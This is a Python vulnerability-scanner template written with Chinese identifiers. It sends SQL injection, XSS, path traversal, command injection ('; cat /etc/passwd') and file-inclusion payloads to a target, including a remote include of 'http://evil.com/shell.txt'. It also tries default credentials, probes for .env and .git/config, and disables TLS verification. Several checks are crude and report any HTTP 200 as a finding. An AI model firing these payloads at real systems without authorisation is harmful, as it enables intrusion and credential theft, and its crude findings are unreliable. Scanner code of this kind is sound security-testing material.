#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
通用漏洞检测模板
支持多种漏洞类型的自动化检测
作者: 自动化安全测试系统
版本: 1.0
"""

import os
import json
import time
import requests
import socket
import ssl
from datetime import datetime
from urllib.parse import urlparse

class 通用漏洞检测器:
    """通用漏洞检测器，支持多种漏洞类型检测"""

    def __init__(self, 目标地址, 漏洞类型="基础漏洞"):
        """
        初始化检测器

        参数:
            目标地址: 目标URL或IP地址
            漏洞类型: 漏洞类型（基础漏洞、逻辑漏洞、配置漏洞、新漏洞）
        """
        self.目标地址 = 目标地址
        self.漏洞类型 = 漏洞类型
        self.检测结果 = {
            "目标地址": 目标地址,
            "漏洞类型": 漏洞类型,
            "检测时间": datetime.now().isoformat(),
            "检测项目": [],
            "发现项": [],
            "风险等级": "待评估",
            "检测状态": "进行中"
        }

        # 解析目标地址
        if "://" in 目标地址:
            self.目标URL = 目标地址
            self.目标主机 = urlparse(目标地址).hostname
            self.目标端口 = urlparse(目标地址).port or (443 if "https" in 目标地址 else 80)
        else:
            self.目标主机 = 目标地址
            self.目标端口 = 443
            self.目标URL = f"https://{目标地址}:{目标端口}"

        # 创建会话
        self.会话 = requests.Session()
        self.会话.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "zh-CN,zh;q=0.9,en;q=0.8"
        })

        # 忽略SSL证书警告
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        self.会话.verify = False

    def 基础漏洞检测(self):
        """基础漏洞检测"""
        print("[*] 进行基础漏洞检测...")

        检测项 = {
            "检测项目": "基础漏洞检测",
            "检测内容": [],
            "发现内容": [],
            "风险等级": "检测"
        }

        # 1. SQL注入检测
        print("  1. SQL注入检测...")
        SQL注入检测 = self.检测SQL注入()
        检测项["检测内容"].append("SQL注入检测")
        if SQL注入检测:
            检测项["发现内容"].extend(SQL注入检测)

        # 2. XSS检测
        print("  2. XSS检测...")
        XSS检测 = self.检测XSS()
        检测项["检测内容"].append("XSS检测")
        if XSS检测:
            检测项["发现内容"].extend(XSS检测)

        # 3. 目录遍历检测
        print("  3. 目录遍历检测...")
        目录遍历检测 = self.检测目录遍历()
        检测项["检测内容"].append("目录遍历检测")
        if 目录遍历检测:
            检测项["发现内容"].extend(目录遍历检测)

        # 4. 文件包含检测
        print("  4. 文件包含检测...")
        文件包含检测 = self.检测文件包含()
        检测项["检测内容"].append("文件包含检测")
        if 文件包含检测:
            检测项["发现内容"].extend(文件包含检测)

        # 5. 命令注入检测
        print("  5. 命令注入检测...")
        命令注入检测 = self.检测命令注入()
        检测项["检测内容"].append("命令注入检测")
        if 命令注入检测:
            检测项["发现内容"].extend(命令注入检测)

        print(f"  [✓] 基础漏洞检测完成，发现 {len(检测项['发现内容'])} 个问题")

        self.检测结果["检测项目"].append("基础漏洞检测")
        self.检测结果["发现项"].append(检测项)

    def 检测SQL注入(self):
        """检测SQL注入漏洞"""
        SQL注入结果 = []

        # SQL注入payload列表
        SQL注入Payloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "admin' --",
            "admin' /*",
            "' UNION SELECT 1,2,3 --",
            "' UNION SELECT 1,2,3,4 --",
            "' AND 1=1 --",
            "' AND 1=2 --"
        ]

        # 测试常见参数
        测试参数 = ["id", "user", "username", "password", "search", "query"]

        for 参数 in 测试参数:
            for payload in SQL注入Payloads:
                try:
                    # 构造测试URL
                    测试URL = f"{self.目标URL}?{参数}={payload}"

                    # 发送请求
                    响应 = self.会话.get(测试URL, timeout=5)

                    # 检查响应
                    if any(错误 in 响应.text.lower() for 错误 in ["sql", "mysql", "oracle", "syntax error"]):
                        发现内容 = f"SQL注入漏洞: 参数 {参数} 可能存在SQL注入"
                        SQL注入结果.append(发现内容)
                        print(f"    [!] {发现内容}")
                        break

                    time.sleep(0.1)

                except Exception as e:
                    continue

        return SQL注入结果

    def 检测XSS(self):
        """检测XSS漏洞"""
        XSS结果 = []

        # XSS payload列表
        XSSPayloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "javascript:alert('XSS')",
            "'-alert('XSS')-'"
        ]

        # 测试常见参数
        测试参数 = ["search", "q", "query", "keyword", "name", "comment"]

        for 参数 in 测试参数:
            for payload in XSSPayloads:
                try:
                    # 构造测试URL
                    测试URL = f"{self.目标URL}?{参数}={payload}"

                    # 发送请求
                    响应 = self.会话.get(测试URL, timeout=5)

                    # 检查响应
                    if payload in 响应.text:
                        发现内容 = f"XSS漏洞: 参数 {参数} 可能存在XSS"
                        XSS结果.append(发现内容)
                        print(f"    [!] {发现内容}")
                        break

                    time.sleep(0.1)

                except Exception as e:
                    continue

        return XSS结果

    def 检测目录遍历(self):
        """检测目录遍历漏洞"""
        目录遍历结果 = []

        # 目录遍历payload列表
        目录遍历Payloads = [
            "../etc/passwd",
            "../../etc/passwd",
            "../../../etc/passwd",
            "../../../../etc/passwd",
            "../windows/win.ini",
            "../../windows/win.ini"
        ]

        # 测试常见参数
        测试参数 = ["file", "path", "dir", "page", "include"]

        for 参数 in 测试参数:
            for payload in 目录遍历Payloads:
                try:
                    # 构造测试URL
                    测试URL = f"{self.目标URL}?{参数}={payload}"

                    # 发送请求
                    响应 = self.会话.get(测试URL, timeout=5)

                    # 检查响应
                    if any(内容 in 响应.text for 内容 in ["root:", "bin:", "daemon:", "[extensions]"]):
                        发现内容 = f"目录遍历漏洞: 参数 {参数} 可能存在目录遍历"
                        目录遍历结果.append(发现内容)
                        print(f"    [!] {发现内容}")
                        break

                    time.sleep(0.1)

                except Exception as e:
                    continue

        return 目录遍历结果

    def 检测文件包含(self):
        """检测文件包含漏洞"""
        文件包含结果 = []

        # 文件包含payload列表
        文件包含Payloads = [
            "/etc/passwd",
            "C:\windows\win.ini",
            "php://filter/convert.base64-encode/resource=index.php",
            "file:///etc/passwd",
            "http://evil.com/shell.txt"
        ]

        # 测试常见参数
        测试参数 = ["file", "page", "include", "path", "document"]

        for 参数 in 测试参数:
            for payload in 文件包含Payloads:
                try:
                    # 构造测试URL
                    测试URL = f"{self.目标URL}?{参数}={payload}"

                    # 发送请求
                    响应 = self.会话.get(测试URL, timeout=5)

                    # 检查响应
                    if any(内容 in 响应.text for 内容 in ["root:", "bin:", "daemon:", "[extensions]"]):
                        发现内容 = f"文件包含漏洞: 参数 {参数} 可能存在文件包含"
                        文件包含结果.append(发现内容)
                        print(f"    [!] {发现内容}")
                        break

                    time.sleep(0.1)

                except Exception as e:
                    continue

        return 文件包含结果

    def 检测命令注入(self):
        """检测命令注入漏洞"""
        命令注入结果 = []

        # 命令注入payload列表
        命令注入Payloads = [
            "| ls",
            "; ls",
            "& dir",
            "| dir",
            "; dir",
            "& ls",
            "| cat /etc/passwd",
            "; cat /etc/passwd"
        ]

        # 测试常见参数
        测试参数 = ["cmd", "command", "exec", "ping", "host"]

        for 参数 in 测试参数:
            for payload in 命令注入Payloads:
                try:
                    # 构造测试URL
                    测试URL = f"{self.目标URL}?{参数}={payload}"

                    # 发送请求
                    响应 = self.会话.get(测试URL, timeout=5)

                    # 检查响应
                    if any(内容 in 响应.text for 内容 in ["bin", "root", "windows", "volume"]):
                        发现内容 = f"命令注入漏洞: 参数 {参数} 可能存在命令注入"
                        命令注入结果.append(发现内容)
                        print(f"    [!] {发现内容}")
                        break

                    time.sleep(0.1)

                except Exception as e:
                    continue

        return 命令注入结果

    def 逻辑漏洞检测(self):
        """逻辑漏洞检测"""
        print("[*] 进行逻辑漏洞检测...")

        检测项 = {
            "检测项目": "逻辑漏洞检测",
            "检测内容": [],
            "发现内容": [],
            "风险等级": "检测"
        }

        # 1. 价格篡改检测
        print("  1. 价格篡改检测...")
        价格篡改检测 = self.检测价格篡改()
        检测项["检测内容"].append("价格篡改检测")
        if 价格篡改检测:
            检测项["发现内容"].extend(价格篡改检测)

        # 2. 权限提升检测
        print("  2. 权限提升检测...")
        权限提升检测 = self.检测权限提升()
        检测项["检测内容"].append("权限提升检测")
        if 权限提升检测:
            检测项["发现内容"].extend(权限提升检测)

        # 3. 会话管理检测
        print("  3. 会话管理检测...")
        会话管理检测 = self.检测会话管理()
        检测项["检测内容"].append("会话管理检测")
        if 会话管理检测:
            检测项["发现内容"].extend(会话管理检测)

        # 4. API逻辑漏洞检测
        print("  4. API逻辑漏洞检测...")
        API逻辑漏洞检测 = self.检测API逻辑漏洞()
        检测项["检测内容"].append("API逻辑漏洞检测")
        if API逻辑漏洞检测:
            检测项["发现内容"].extend(API逻辑漏洞检测)

        # 5. 业务逻辑漏洞检测
        print("  5. 业务逻辑漏洞检测...")
        业务逻辑漏洞检测 = self.检测业务逻辑漏洞()
        检测项["检测内容"].append("业务逻辑漏洞检测")
        if 业务逻辑漏洞检测:
            检测项["发现内容"].extend(业务逻辑漏洞检测)

        print(f"  [✓] 逻辑漏洞检测完成，发现 {len(检测项['发现内容'])} 个问题")

        self.检测结果["检测项目"].append("逻辑漏洞检测")
        self.检测结果["发现项"].append(检测项)

    def 检测价格篡改(self):
        """检测价格篡改漏洞"""
        价格篡改结果 = []

        # 价格参数列表
        价格参数 = ["price", "amount", "total", "cost", "fee"]

        for 参数 in 价格参数:
            try:
                # 测试负数价格
                测试URL = f"{self.目标URL}?{参数}=-1"
                响应 = self.会话.get(测试URL, timeout=5)

                if 响应.status_code == 200:
                    发现内容 = f"价格篡改漏洞: 参数 {参数} 可能接受负数价格"
                    价格篡改结果.append(发现内容)
                    print(f"    [!] {发现内容}")

                # 测试零价格
                测试URL = f"{self.目标URL}?{参数}=0"
                响应 = self.会话.get(测试URL, timeout=5)

                if 响应.status_code == 200:
                    发现内容 = f"价格篡改漏洞: 参数 {参数} 可能接受零价格"
                    价格篡改结果.append(发现内容)
                    print(f"    [!] {发现内容}")

                time.sleep(0.1)

            except Exception as e:
                continue

        return 价格篡改结果

    def 检测权限提升(self):
        """检测权限提升漏洞"""
        权限提升结果 = []

        # 测试垂直越权
        try:
            # 访问管理接口
            管理接口 = ["/admin", "/administrator", "/manage", "/console"]

            for 接口 in 管理接口:
                测试URL = f"{self.目标URL}{接口}"
                响应 = self.会话.get(测试URL, timeout=5)

                if 响应.status_code == 200:
                    发现内容 = f"权限提升漏洞: 管理接口 {接口} 可能未授权访问"
                    权限提升结果.append(发现内容)
                    print(f"    [!] {发现内容}")

                time.sleep(0.1)

        except Exception as e:
            pass

        return 权限提升结果

    def 检测会话管理(self):
        """检测会话管理漏洞"""
        会话管理结果 = []

        try:
            # 检查会话Cookie
            响应 = self.会话.get(self.目标URL, timeout=5)

            if "session" in 响应.cookies or "token" in 响应.cookies:
                # 检查Cookie安全属性
                for cookie in 响应.cookies:
                    if not cookie.secure:
                        发现内容 = f"会话管理漏洞: Cookie {cookie.name} 未设置Secure属性"
                        会话管理结果.append(发现内容)
                        print(f"    [!] {发现内容}")

                    if not cookie.has_nonstandard_attr("HttpOnly"):
                        发现内容 = f"会话管理漏洞: Cookie {cookie.name} 未设置HttpOnly属性"
                        会话管理结果.append(发现内容)
                        print(f"    [!] {发现内容}")

        except Exception as e:
            pass

        return 会话管理结果

    def 检测API逻辑漏洞(self):
        """检测API逻辑漏洞"""
        API逻辑漏洞结果 = []

        # 测试常见API接口
        API接口 = ["/api", "/api/v1", "/api/v2", "/rest", "/graphql"]

        for 接口 in API接口:
            try:
                测试URL = f"{self.目标URL}{接口}"
                响应 = self.会话.get(测试URL, timeout=5)

                if 响应.status_code == 200:
                    发现内容 = f"API逻辑漏洞: API接口 {接口} 存在"
                    API逻辑漏洞结果.append(发现内容)
                    print(f"    [!] {发现内容}")

                time.sleep(0.1)

            except Exception as e:
                continue

        return API逻辑漏洞结果

    def 检测业务逻辑漏洞(self):
        """检测业务逻辑漏洞"""
        业务逻辑漏洞结果 = []

        # 测试常见业务逻辑漏洞
        测试项目 = [
            "测试验证码绕过",
            "测试短信轰炸",
            "测试并发请求",
            "测试条件竞争"
        ]

        for 项目 in 测试项目:
            发现内容 = f"业务逻辑漏洞: {项目} - 需要手动测试"
            业务逻辑漏洞结果.append(发现内容)
            print(f"    [!] {发现内容}")

        return 业务逻辑漏洞结果

    def 配置漏洞检测(self):
        """配置漏洞检测"""
        print("[*] 进行配置漏洞检测...")

        检测项 = {
            "检测项目": "配置漏洞检测",
            "检测内容": [],
            "发现内容": [],
            "风险等级": "检测"
        }

        # 1. 默认凭据检测
        print("  1. 默认凭据检测...")
        默认凭据检测 = self.检测默认凭据()
        检测项["检测内容"].append("默认凭据检测")
        if 默认凭据检测:
            检测项["发现内容"].extend(默认凭据检测)

        # 2. 信息泄露检测
        print("  2. 信息泄露检测...")
        信息泄露检测 = self.检测信息泄露()
        检测项["检测内容"].append("信息泄露检测")
        if 信息泄露检测:
            检测项["发现内容"].extend(信息泄露检测)

        # 3. 不安全配置检测
        print("  3. 不安全配置检测...")
        不安全配置检测 = self.检测不安全配置()
        检测项["检测内容"].append("不安全配置检测")
        if 不安全配置检测:
            检测项["发现内容"].extend(不安全配置检测)

        print(f"  [✓] 配置漏洞检测完成，发现 {len(检测项['发现内容'])} 个问题")

        self.检测结果["检测项目"].append("配置漏洞检测")
        self.检测结果["发现项"].append(检测项)

    def 检测默认凭据(self):
        """检测默认凭据漏洞"""
        默认凭据结果 = []

        # 默认凭据列表
        默认凭据 = [
            {"username": "admin", "password": "admin"},
            {"username": "admin", "password": "123456"},
            {"username": "admin", "password": "password"},
            {"username": "root", "password": "root"},
            {"username": "test", "password": "test"}
        ]

        for 凭据 in 默认凭据:
            try:
                # 测试登录接口
                登录数据 = {
                    "username": 凭据["username"],
                    "password": 凭据["password"]
                }

                响应 = self.会话.post(f"{self.目标URL}/login", data=登录数据, timeout=5)

                if "success" in 响应.text.lower() or "welcome" in 响应.text.lower():
                    发现内容 = f"默认凭据漏洞: 用户名 {凭据['username']} 密码 {凭据['password']} 可能有效"
                    默认凭据结果.append(发现内容)
                    print(f"    [!] {发现内容}")

                time.sleep(0.1)

            except Exception as e:
                continue

        return 默认凭据结果

    def 检测信息泄露(self):
        """检测信息泄露漏洞"""
        信息泄露结果 = []

        # 敏感文件列表
        敏感文件 = [
            "/robots.txt",
            "/sitemap.xml",
            "/.git/config",
            "/.env",
            "/config.php",
            "/config.json",
            "/web.config",
            "/application.properties"
        ]

        for 文件 in 敏感文件:
            try:
                测试URL = f"{self.目标URL}{文件}"
                响应 = self.会话.get(测试URL, timeout=5)

                if 响应.status_code == 200:
                    发现内容 = f"信息泄露漏洞: 敏感文件 {文件} 可访问"
                    信息泄露结果.append(发现内容)
                    print(f"    [!] {发现内容}")

                time.sleep(0.1)

            except Exception as e:
                continue

        return 信息泄露结果

    def 检测不安全配置(self):
        """检测不安全配置漏洞"""
        不安全配置结果 = []

        # 检查HTTP方法
        try:
            响应 = self.会话.options(self.目标URL, timeout=5)

            if "OPTIONS" in 响应.headers.get("Allow", ""):
                发现内容 = f"不安全配置: OPTIONS方法已启用"
                不安全配置结果.append(发现内容)
                print(f"    [!] {发现内容}")

        except Exception as e:
            pass

        return 不安全配置结果

    def 生成检测报告(self):
        """生成检测报告"""
        print("[*] 生成检测报告...")

        # 计算检测统计
        检测项目数 = len(self.检测结果["检测项目"])
        发现项数 = len(self.检测结果["发现项"])

        # 评估风险等级
        风险等级 = "低"
        总发现数 = sum(len(发现项["发现内容"]) for 发现项 in self.检测结果["发现项"])

        if 总发现数 > 10:
            风险等级 = "高"
        elif 总发现数 > 5:
            风险等级 = "中"

        self.检测结果["风险等级"] = 风险等级
        self.检测结果["检测状态"] = "完成"
        self.检测结果["检测统计"] = {
            "检测项目数": 检测项目数,
            "发现项数": 发现项数,
            "总发现数": 总发现数,
            "检测时间": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }

        print(f"  [✓] 检测报告生成完成")
        print(f"  检测项目数: {检测项目数}")
        print(f"  发现项数: {发现项数}")
        print(f"  总发现数: {总发现数}")
        print(f"  风险等级: {风险等级}")

        return self.检测结果

    def 保存检测报告(self, 文件路径):
        """保存检测报告"""
        print(f"[*] 保存检测报告到: {文件路径}")

        try:
            with open(文件路径, 'w', encoding='utf-8') as f:
                json.dump(self.检测结果, f, ensure_ascii=False, indent=2)

            print(f"  [✓] 检测报告保存成功")
            return True

        except Exception as e:
            print(f"  [!] 保存检测报告出错: {e}")
            return False

    def 运行完整检测(self):
        """运行完整检测"""
        print(f"[*] 开始对 {self.目标地址} 进行完整漏洞检测")
        print("=" * 60)

        开始时间 = time.time()

        # 根据漏洞类型选择检测方法
        if self.漏洞类型 == "基础漏洞":
            self.基础漏洞检测()
        elif self.漏洞类型 == "逻辑漏洞":
            self.逻辑漏洞检测()
        elif self.漏洞类型 == "配置漏洞":
            self.配置漏洞检测()
        elif self.漏洞类型 == "新漏洞":
            # 新漏洞检测需要手动分析
            print("[*] 新漏洞检测需要手动分析...")
        else:
            # 运行所有检测
            self.基础漏洞检测()
            self.逻辑漏洞检测()
            self.配置漏洞检测()

        # 生成检测报告
        检测结果 = self.生成检测报告()

        # 计算检测时长
        检测时长 = time.time() - 开始时间
        检测结果["检测时长"] = f"{检测时长:.2f}秒"

        print("\n" + "=" * 60)
        print("漏洞检测完成")
        print("=" * 60)
        print(f"目标地址: {self.目标地址}")
        print(f"漏洞类型: {self.漏洞类型}")
        print(f"检测时长: {检测时长:.2f}秒")
        print(f"检测项目数: {检测结果['检测统计']['检测项目数']}")
        print(f"总发现数: {检测结果['检测统计']['总发现数']}")
        print(f"风险等级: {检测结果['风险等级']}")

        return 检测结果

def 主函数():
    """主函数"""
    print("通用漏洞检测模板")
    print("=" * 60)

    # 示例使用
    目标地址 = "https://example.com"
    漏洞类型 = "基础漏洞"

    # 创建检测器
    检测器 = 通用漏洞检测器(目标地址, 漏洞类型)

    # 运行完整检测
    检测结果 = 检测器.运行完整检测()

    # 保存检测报告
    当前时间 = datetime.now().strftime("%Y%m%d_%H%M%S")
    报告文件名 = f"漏洞检测报告_{当前时间}.json"
    报告路径 = os.path.join(r"C:\Users\User\Documents\lingxi-claw\20260417-14-12-41\学习计划\reports", 报告文件名)

    检测器.保存检测报告(报告路径)

    print(f"\n[✓] 检测完成，报告已保存到: {报告路径}")

    return 检测结果

if __name__ == "__main__":
    主函数()
